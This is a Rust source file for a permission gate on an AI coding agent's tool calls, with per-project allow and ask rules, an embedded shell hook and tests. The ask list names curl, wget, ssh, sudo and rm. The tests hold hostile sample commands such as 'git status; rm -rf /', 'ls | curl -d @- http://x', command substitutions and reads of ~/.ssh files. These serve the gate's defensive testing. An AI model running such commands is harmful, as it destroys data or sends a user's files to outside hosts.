//! Safe-command lists: per-project rules such as "always allow `bun test`, reads"
//! and "always ask for `rm`, `git push`, network". Off until you turn them on.
//!
//! A rule is `Tool` or `Tool(glob)`: `Read`, `Bash(git status*)`, `mcp__*`. In a
//! glob, `*` is any text and `?` one character. A Bash command is split on
//! `;`, `&`, `|` and newlines and every part is checked: one part matching an
//! ask rule asks, and the command is allowed only when every part matches an
//! allow rule and it has no `$`, backticks, redirects or git options that write files.
//! An allow rule without a glob covers only files inside the chat's folder. Anything else falls
//! through to the agent's own permission prompt, so the only way these rules
//! ask less than before is what you list under "allow".
//!
//! Terminal chats: Claude's PreToolUse hook runs `corral-safety.sh`, which reads
//! `safety.tsv` (written here) and prints the decision. Structured chats: the
//! `can_use_tool` request is checked by [`decide`] and answered right away.
use crate::Core;
use serde::{Deserialize, Serialize};
use std::collections::BTreeMap;
use std::path::{Path, PathBuf};

#[derive(Clone, Debug, Default, PartialEq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct Rules {
    #[serde(default)]
    pub allow: Vec<String>,
    #[serde(default)]
    pub ask: Vec<String>,
}

#[derive(Clone, Debug, PartialEq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct SafetyPrefs {
    /// Rules apply only when this is on.
    #[serde(default)]
    pub enabled: bool,
    #[serde(default = "default_rules")]
    pub global: Rules,
    /// Folder path → extra rules for chats in it (and its subfolders/worktrees).
    #[serde(default)]
    pub projects: BTreeMap<String, Rules>,
}

impl Default for SafetyPrefs {
    fn default() -> Self {
        Self { enabled: false, global: default_rules(), projects: BTreeMap::new() }
    }
}

/// Reads, searches and a few harmless git and test commands; deletes, pushes,
/// network and sudo always ask.
pub fn default_rules() -> Rules {
    let v = |a: &[&str]| a.iter().map(|s| s.to_string()).collect();
    Rules {
        allow: v(&["Read", "Grep", "Glob", "Bash(git status*)", "Bash(git diff*)", "Bash(git log*)", "Bash(ls*)", "Bash(pwd)", "Bash(bun test*)", "Bash(cargo test*)", "Bash(npm test*)"]),
        ask: v(&["Bash(rm *)", "Bash(git push*)", "Bash(git reset --hard*)", "Bash(sudo *)", "Bash(curl *)", "Bash(wget *)", "Bash(ssh *)", "Bash(scp *)", "WebFetch", "WebSearch"]),
    }
}

#[derive(Clone, Copy, Debug, PartialEq, Eq, Serialize)]
#[serde(rename_all = "camelCase")]
pub enum Decision {
    Allow,
    Ask,
    /// No rule says: the agent's own prompt decides.
    Default,
}

/// A parsed rule: tool-name glob and optional argument glob.
#[derive(Clone, Debug, PartialEq)]
pub struct Rule {
    pub tool: String,
    pub arg: Option<String>,
}

/// `Tool` or `Tool(glob)`. Refuses characters the hook's shell globbing would
/// read differently (`[`, `]`, `\`) and tabs/newlines (the rules file format).
pub fn parse_rule(s: &str) -> Result<Rule, String> {
    let s = s.trim();
    if s.is_empty() {
        return Err("Empty rule.".into());
    }
    if s.chars().any(|c| matches!(c, '[' | ']' | '\\' | '\t' | '\n' | '\r')) {
        return Err(format!("“{s}”: [ ] \\ and tabs aren't allowed in rules."));
    }
    let (tool, arg) = match s.find('(') {
        Some(i) if s.ends_with(')') => (s[..i].trim(), Some(s[i + 1..s.len() - 1].trim().to_string())),
        Some(_) => return Err(format!("“{s}”: missing closing ).")),
        None => (s, None),
    };
    if tool.is_empty() || !tool.chars().all(|c| c.is_ascii_alphanumeric() || c == '_' || c == '*' || c == '-') {
        return Err(format!("“{s}”: start with a tool name, like Bash(git status*) or Read."));
    }
    Ok(Rule { tool: tool.to_string(), arg: arg.filter(|a| !a.is_empty()) })
}

/// Shell-style glob: `*` any text, `?` one character, the rest literal.
pub fn glob(pat: &str, text: &str) -> bool {
    let p: Vec<char> = pat.chars().collect();
    let t: Vec<char> = text.chars().collect();
    let (mut pi, mut ti) = (0, 0);
    let (mut star, mut mark) = (None, 0);
    while ti < t.len() {
        if pi < p.len() && (p[pi] == '?' || p[pi] == t[ti]) {
            pi += 1;
            ti += 1;
        } else if pi < p.len() && p[pi] == '*' {
            star = Some(pi);
            mark = ti;
            pi += 1;
        } else if let Some(s) = star {
            pi = s + 1;
            mark += 1;
            ti = mark;
        } else {
            return false;
        }
    }
    p[pi..].iter().all(|c| *c == '*')
}

/// The text a rule's glob is matched against: the command, path, URL or pattern.
pub fn tool_arg(input: &serde_json::Value) -> String {
    ["command", "file_path", "url", "pattern", "path", "query"].iter().find_map(|k| input.get(*k).and_then(|v| v.as_str())).unwrap_or("").to_string()
}

/// Parts of a command, split like the hook does.
pub fn segments(tool: &str, arg: &str) -> Vec<String> {
    let parts: Vec<String> = if tool == "Bash" { arg.split([';', '&', '|', '\n']).map(|s| s.trim().to_string()).filter(|s| !s.is_empty()).collect() } else { vec![arg.trim().to_string()] };
    if parts.is_empty() {
        vec![String::new()]
    } else {
        parts
    }
}

/// Git options that write a file, run a program or read outside the repo, however they're quoted.
const GIT_RISKY: [&str; 5] = ["*git*difftool*", "*git*--out*", "*git*--ext*", "*git*--no-ind*", "*git*{*"];

fn risky(tool: &str, arg: &str) -> bool {
    if tool != "Bash" {
        return arg.trim().contains('\n');
    }
    let plain: String = arg.chars().filter(|c| !matches!(c, '"' | '\'' | '\\')).collect();
    arg.contains(['$', '`', '>', '<']) || GIT_RISKY.iter().any(|g| glob(g, &plain))
}

/// The files a call names, for tools that take one.
fn paths(input: &serde_json::Value) -> Vec<&str> {
    ["file_path", "notebook_path", "path"].iter().filter_map(|k| input.get(*k)?.as_str()).filter(|p| !p.is_empty()).collect()
}

fn climbs(p: &str) -> bool {
    p.split('/').any(|c| c == "..")
}

/// It names something outside `root` (links followed), or something that can't be placed.
fn outside(tool: &str, input: &serde_json::Value, root: &Path) -> bool {
    let Ok(root) = root.canonicalize() else { return true };
    let inside = |p: &str| {
        let f = root.join(p);
        let real = f.canonicalize().or_else(|e| if f.is_symlink() { Err(e) } else { f.parent().unwrap_or(&f).canonicalize() });
        !p.starts_with('~') && real.is_ok_and(|r| r.starts_with(&root))
    };
    let pat = input.get("pattern").and_then(|p| p.as_str()).unwrap_or("");
    !paths(input).into_iter().all(inside) || (tool == "Glob" && (pat.starts_with(['/', '~']) || climbs(pat)))
}

fn hits(r: &Rule, tool: &str, seg: &str) -> bool {
    glob(&r.tool, tool) && r.arg.as_deref().map(|g| glob(g, seg)).unwrap_or(true)
}

/// What the rules say about one tool call made in the chat folder `root`.
pub fn decide(rules: &Rules, tool: &str, input: &serde_json::Value, root: &Path) -> Decision {
    let parse = |v: &[String]| v.iter().filter_map(|s| parse_rule(s).ok()).collect::<Vec<_>>();
    let (allow, ask) = (parse(&rules.allow), parse(&rules.ask));
    let arg = tool_arg(input);
    let segs = segments(tool, &arg);
    if segs.iter().any(|s| ask.iter().any(|r| hits(r, tool, s))) {
        return Decision::Ask;
    }
    if risky(tool, &arg) || (tool != "Bash" && paths(input).into_iter().any(climbs)) {
        return Decision::Default;
    }
    let out = tool != "Bash" && outside(tool, input, root);
    if segs.iter().all(|s| allow.iter().any(|r| hits(r, tool, s) && (r.arg.is_some() || !out))) {
        return Decision::Allow;
    }
    Decision::Default
}

/// The rules that apply in `folder`: global plus every project containing it.
pub fn rules_for(p: &SafetyPrefs, folder: &str) -> Rules {
    let mut out = p.global.clone();
    for (proj, r) in &p.projects {
        if folder == proj || folder.starts_with(&format!("{}/", proj.trim_end_matches('/'))) {
            out.allow.extend(r.allow.iter().cloned());
            out.ask.extend(r.ask.iter().cloned());
        }
    }
    out
}

/// One line per rule for the hook: `decision<TAB>project<TAB>tool<TAB>glob`.
pub fn to_tsv(p: &SafetyPrefs) -> String {
    if !p.enabled {
        return String::new();
    }
    let mut out = String::new();
    let mut put = |proj: &str, r: &Rules| {
        for (d, list) in [("ask", &r.ask), ("allow", &r.allow)] {
            for s in list {
                if let Ok(rule) = parse_rule(s) {
                    out.push_str(&format!("{d}\t{proj}\t{}\t{}\n", rule.tool, rule.arg.unwrap_or_default()));
                }
            }
        }
    };
    put("*", &p.global);
    for (proj, r) in &p.projects {
        put(proj.trim_end_matches('/'), r);
    }
    out
}

/// Run from the PreToolUse hook, with the saved tool call in `$CORRAL_TOOL`. If there are rules
/// and the call can't be read, it asks.
pub const SCRIPT: &str = r#"#!/bin/sh
# Corral safe-command lists. Prints a PreToolUse decision, or nothing.
rules="$(dirname "$0")/safety.tsv"
f="$CORRAL_TOOL"
[ -s "$rules" ] || exit 0
say() { printf '{"hookSpecificOutput":{"hookEventName":"PreToolUse","permissionDecision":"%s","permissionDecisionReason":"Corral: %s"}}\n' "$1" "$2"; exit 0; }
x() { /usr/bin/plutil -extract "$1" raw -o - "$f" 2>/dev/null; }
tool=$(x tool_name) || say ask "couldn't check this against your always-ask list"
arg=""
for k in command file_path url pattern path query; do
  if v=$(x "tool_input.$k"); then arg="$v"; break; fi
done
if [ "$tool" = Bash ]; then
  segs=$(printf '%s\n' "$arg" | tr ';&|' '\n\n\n' | sed 's/^[[:space:]]*//;s/[[:space:]]*$//' | grep -v '^$')
else
  segs=$(printf '%s' "$arg" | sed 's/^[[:space:]]*//;s/[[:space:]]*$//')
fi
risky=""; out=""
if [ "$tool" = Bash ]; then
  case "$arg" in *'$'*|*'`'*|*'>'*|*'<'*) risky=1 ;; esac
  case "$(printf '%s' "$arg" | tr -d "\"'\\\\")" in *git*--out*|*git*--ext*|*git*--no-ind*|*git*difftool*|*git*'{'*) risky=1 ;; esac
else
  [ "$(printf '%s\n' "$segs" | wc -l)" -gt 1 ] && risky=1
  # Files outside the chat's folder (links followed) need a rule that names them.
  root=$(/bin/realpath "${CLAUDE_PROJECT_DIR:-$PWD}" 2>/dev/null) || out=1
  for k in file_path notebook_path path; do
    p=$(x "tool_input.$k") && [ -n "$p" ] || continue
    case "/$p/" in */../*) risky=1 ;; esac
    case "$p" in "~"*) out=1; continue ;; /*) ;; *) p="$root/$p" ;; esac
    r=$(/bin/realpath "$p" 2>/dev/null) || { [ ! -L "$p" ] && r=$(/bin/realpath "$(dirname "$p")" 2>/dev/null); } || r=""
    case "$r/" in "$root"/*) ;; *) out=1 ;; esac
  done
  if [ "$tool" = Glob ]; then
    p=$(x tool_input.pattern); case "$p" in /*|"~"*) out=1 ;; esac
    case "/$p/" in */../*) out=1 ;; esac
  fi
fi
tab=$(printf '\t')
ask=""; all=1
while IFS= read -r seg; do
  hit=""
  while IFS="$tab" read -r d proj rt rg; do
    if [ "$proj" != "*" ]; then case "$PWD/" in "$proj"/*) ;; *) continue ;; esac; fi
    case "$tool" in $rt) ;; *) continue ;; esac
    if [ -n "$rg" ]; then case "$seg" in $rg) ;; *) continue ;; esac; fi
    [ "$d" = ask ] && ask=1
    [ "$d" = allow ] && { [ -n "$rg" ] || [ -z "$out" ]; } && hit=1
  done < "$rules"
  [ -n "$hit" ] || all=""
done <<EOF
$segs
EOF
[ -n "$ask" ] && say ask "on your always-ask list"
[ -n "$all" ] && [ -z "$risky" ] && say allow "on your safe-command list"
exit 0
"#;

fn prefs_path(data: &Path) -> PathBuf {
    data.join("safety.json")
}

pub fn load(data: &Path) -> SafetyPrefs {
    std::fs::read_to_string(prefs_path(data)).ok().and_then(|s| serde_json::from_str(&s).ok()).unwrap_or_default()
}

/// Writes the hook script and rules file next to Corral's other hooks.
pub fn install(data: &Path, p: &SafetyPrefs) -> Result<(), String> {
    use std::os::unix::fs::PermissionsExt;
    let dir = data.join("hooks");
    std::fs::create_dir_all(&dir).map_err(|e| e.to_string())?;
    let script = dir.join("corral-safety.sh");
    std::fs::write(&script, SCRIPT).map_err(|e| e.to_string())?;
    std::fs::set_permissions(&script, std::fs::Permissions::from_mode(0o700)).map_err(|e| e.to_string())?;
    let tmp = dir.join("safety.tsv.tmp");
    std::fs::write(&tmp, to_tsv(p)).map_err(|e| e.to_string())?;
    std::fs::rename(&tmp, dir.join("safety.tsv")).map_err(|e| e.to_string())
}

impl Core {
    pub fn safety_prefs(&self) -> SafetyPrefs {
        load(&self.data_dir)
    }

    pub fn set_safety_prefs(&self, mut p: SafetyPrefs) -> Result<SafetyPrefs, String> {
        let tidy = |v: &mut Vec<String>| -> Result<(), String> {
            *v = v.iter().map(|s| s.trim().to_string()).filter(|s| !s.is_empty()).collect();
            v.iter().try_for_each(|s| parse_rule(s).map(|_| ()))
        };
        tidy(&mut p.global.allow)?;
        tidy(&mut p.global.ask)?;
        let mut projects = BTreeMap::new();
        for (k, mut r) in std::mem::take(&mut p.projects) {
            let k = k.trim().trim_end_matches('/').to_string();
            if !k.starts_with('/') || k.contains('\t') || k.contains('\n') {
                return Err(format!("“{k}”: use the folder's full path."));
            }
            tidy(&mut r.allow)?;
            tidy(&mut r.ask)?;
            projects.insert(k, r);
        }
        p.projects = projects;
        crate::store::write_private(&prefs_path(&self.data_dir), &serde_json::to_string_pretty(&p).map_err(|e| e.to_string())?)?;
        install(&self.data_dir, &p)?;
        Ok(p)
    }

    /// Structured chats: what the rules say about a `can_use_tool` request.
    pub(crate) fn safety_decide(&self, chat_id: &str, tool: &str, input: &serde_json::Value) -> Decision {
        let p = self.safety_prefs();
        if !p.enabled {
            return Decision::Default;
        }
        let folder = self.db.lock().unwrap_or_else(std::sync::PoisonError::into_inner).chats.iter().find(|c| c.id == chat_id).map(|c| c.cwd.clone());
        match folder {
            Some(f) => decide(&rules_for(&p, &f), tool, input, Path::new(&f)),
            None => Decision::Default,
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    fn bash(c: &str) -> serde_json::Value {
        json!({ "command": c })
    }

    #[test]
    fn globs() {
        assert!(glob("git status*", "git status --short"));
        assert!(glob("git status*", "git status"));
        assert!(!glob("git status*", "git stash"));
        assert!(glob("rm *", "rm -rf build"));
        assert!(!glob("rm *", "rmdir x"));
        assert!(glob("mcp__*", "mcp__github__x"));
        assert!(glob("a?c", "abc"));
        assert!(glob("*", ""));
        assert!(!glob("", "x"));
    }

    #[test]
    fn parses_rules() {
        assert_eq!(parse_rule("Read").unwrap(), Rule { tool: "Read".into(), arg: None });
        assert_eq!(parse_rule(" Bash(git push*) ").unwrap(), Rule { tool: "Bash".into(), arg: Some("git push*".into()) });
        assert!(parse_rule("Bash(rm [a]*)").is_err());
        assert!(parse_rule("Bash(rm").is_err());
        assert!(parse_rule("(x)").is_err());
        assert!(parse_rule("").is_err());
    }

    #[test]
    fn decides() {
        let r = default_rules();
        let decide = |r: &Rules, t: &str, i: &serde_json::Value| super::decide(r, t, i, Path::new("/private/etc"));
        assert_eq!(decide(&r, "Bash", &bash("git status")), Decision::Allow);
        assert_eq!(decide(&r, "Bash", &bash("git status && git diff --stat")), Decision::Allow);
        assert_eq!(decide(&r, "Read", &json!({"file_path": "/private/etc/hosts"})), Decision::Allow);
        // Only the chat's own folder, however the path is written.
        for p in ["/private/var/db", "/etc/../var/db", "../var/db", "~/.ssh/config", "/x/a.rs"] {
            assert_eq!(decide(&r, "Read", &json!({"file_path": p})), Decision::Default, "{p}");
        }
        assert_eq!(decide(&r, "Read", &json!({"file_path": "/etc/hosts"})), Decision::Allow, "a link into the folder");
        assert_eq!(decide(&r, "Grep", &json!({"pattern": "x"})), Decision::Allow);
        assert_eq!(decide(&r, "Glob", &json!({"pattern": "/Users/**"})), Decision::Default);
        // Git options that write files, quoted or not.
        for c in ["git log --output=x", "git log --o\"ut\"put=x", "git diff --ext-diff", "git diff --no-index a b", "git difftool -x sh", "git log --{outpu,x}t=f", "git log $X"] {
            assert_eq!(decide(&r, "Bash", &bash(c)), Decision::Default, "{c}");
        }
        // One bad part asks, even hidden after a safe one.
        assert_eq!(decide(&r, "Bash", &bash("git status; rm -rf /")), Decision::Ask);
        assert_eq!(decide(&r, "Bash", &bash("ls | curl -d @- http://x")), Decision::Ask);
        assert_eq!(decide(&r, "Bash", &bash("git push origin main")), Decision::Ask);
        assert_eq!(decide(&r, "WebFetch", &json!({"url": "https://x"})), Decision::Ask);
        // Not listed, or a substitution/redirect: the agent's own prompt.
        assert_eq!(decide(&r, "Bash", &bash("make")), Decision::Default);
        assert_eq!(decide(&r, "Bash", &bash("git status $(touch x)")), Decision::Default);
        assert_eq!(decide(&r, "Bash", &bash("ls > out.txt")), Decision::Default);
        assert_eq!(decide(&r, "Edit", &json!({"file_path": "a"})), Decision::Default);
        // Ask beats allow.
        let both = Rules { allow: vec!["Bash".into()], ask: vec!["Bash(git push*)".into()] };
        assert_eq!(decide(&both, "Bash", &bash("git push")), Decision::Ask);
        assert_eq!(decide(&both, "Bash", &bash("make")), Decision::Allow);
        // No rules: never allows.
        assert_eq!(decide(&Rules::default(), "Read", &json!({})), Decision::Default);
    }

    #[test]
    fn project_rules_add_to_global() {
        let mut p = SafetyPrefs { enabled: true, global: Rules::default(), projects: BTreeMap::new() };
        p.projects.insert("/code/app".into(), Rules { allow: vec!["Bash(make*)".into()], ask: vec![] });
        let decide = |r: &Rules, t: &str, i: &serde_json::Value| super::decide(r, t, i, Path::new("/"));
        assert_eq!(decide(&rules_for(&p, "/code/app/sub"), "Bash", &bash("make")), Decision::Allow);
        assert_eq!(decide(&rules_for(&p, "/code/app2"), "Bash", &bash("make")), Decision::Default);
        assert!(to_tsv(&p).contains("allow\t/code/app\tBash\tmake*\n"));
        p.enabled = false;
        assert_eq!(to_tsv(&p), "");
    }

    /// The hook script gives the same answers as `decide` for the same rules.
    #[test]
    fn hook_script_matches_decide() {
        let dir = std::env::temp_dir().join(format!("corral-safety-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        let proj = dir.join("proj");
        std::fs::create_dir_all(&proj).unwrap();
        // macOS temp paths go through a symlink; the shell's $PWD is the real one.
        let dir = dir.canonicalize().unwrap();
        let proj = proj.canonicalize().unwrap();
        let mut p = SafetyPrefs { enabled: true, ..Default::default() };
        p.projects.insert(proj.to_string_lossy().into(), Rules { allow: vec!["Bash(make*)".into()], ask: vec![] });
        install(&dir, &p).unwrap();
        std::fs::write(dir.join("in.rs"), "x").unwrap();
        std::os::unix::fs::symlink("/etc/hosts", proj.join("link")).unwrap();
        std::os::unix::fs::symlink("/nope/x", proj.join("dangling")).unwrap();
        let run = |cwd: &Path, tool: &str, input: serde_json::Value| -> String {
            std::fs::write(dir.join("call"), json!({"session_id": "s", "x": null, "tool_name": tool, "tool_input": input}).to_string()).unwrap();
            let out = std::process::Command::new(dir.join("hooks/corral-safety.sh")).current_dir(cwd).env("CORRAL_TOOL", dir.join("call")).env_remove("CLAUDE_PROJECT_DIR").env("PWD", cwd).output().unwrap();
            let s = String::from_utf8_lossy(&out.stdout).to_string();
            if s.contains("\"ask\"") {
                "ask".into()
            } else if s.contains("\"allow\"") {
                "allow".into()
            } else {
                assert!(s.is_empty(), "{s}");
                "default".into()
            }
        };
        let cases: Vec<(&Path, &str, serde_json::Value)> = vec![
            (&dir, "Bash", bash("git status")),
            (&dir, "Bash", bash("git status && git diff")),
            (&dir, "Bash", bash("git status; rm -rf /")),
            (&dir, "Bash", bash("git push")),
            (&dir, "Bash", bash("ls\ncurl http://x")),
            (&dir, "Bash", bash("make")),
            (&proj, "Bash", bash("make test")),
            (&dir, "Bash", bash("git status > x")),
            (&dir, "Bash", bash("git log `whoami`")),
            (&dir, "Bash", bash("git status*")),
            (&dir, "Bash", bash("git log --o\"ut\"put=x")),
            (&dir, "Bash", bash("git diff --no-index a b")),
            (&dir, "Bash", bash("git log --{outpu,x}t=f")),
            (&dir, "Bash", bash("git log $X")),
            (&dir, "Read", json!({"file_path": "/etc/hosts"})),
            (&dir, "Read", json!({"file_path": dir.join("in.rs")})),
            (&dir, "Read", json!({"file_path": "in.rs"})),
            (&dir, "Read", json!({"file_path": "new.rs"})),
            (&proj, "Read", json!({"file_path": "link"})),
            (&proj, "Read", json!({"file_path": "dangling"})),
            (&proj, "Read", json!({"file_path": "../in.rs"})),
            (&proj, "Read", json!({"file_path": dir.join("in.rs")})),
            (&dir, "Read", json!({"file_path": "~/.ssh/id"})),
            (&dir, "Grep", json!({"pattern": "x", "path": "/etc"})),
            (&dir, "Grep", json!({"pattern": "x", "path": "."})),
            (&dir, "Glob", json!({"pattern": "/etc/*"})),
            (&dir, "Glob", json!({"pattern": "**/*.rs"})),
            (&dir, "Edit", json!({"file_path": "a.rs"})),
            (&dir, "WebFetch", json!({"url": "https://x"})),
        ];
        for (cwd, tool, input) in cases {
            let want = match decide(&rules_for(&p, &cwd.to_string_lossy()), tool, &input, cwd) {
                Decision::Allow => "allow",
                Decision::Ask => "ask",
                Decision::Default => "default",
            };
            assert_eq!(run(cwd, tool, input.clone()), want, "{tool} {input} in {}", cwd.display());
        }
        // Too long or broken to read: ask, never silently pass.
        assert_eq!(run(&dir, "Bash", bash(&format!("git push --force {}", "a".repeat(9000)))), "ask");
        std::fs::write(dir.join("call"), "{\"tool_name\":\"Bash\",\"tool_in").unwrap();
        let o = std::process::Command::new(dir.join("hooks/corral-safety.sh")).current_dir(&dir).env("CORRAL_TOOL", dir.join("call")).output().unwrap();
        assert!(String::from_utf8_lossy(&o.stdout).contains("\"ask\""));
        // Turned off: the script says nothing.
        p.enabled = false;
        install(&dir, &p).unwrap();
        assert_eq!(run(&dir, "Bash", bash("git status")), "default");
        let _ = std::fs::remove_dir_all(&dir);
    }
}
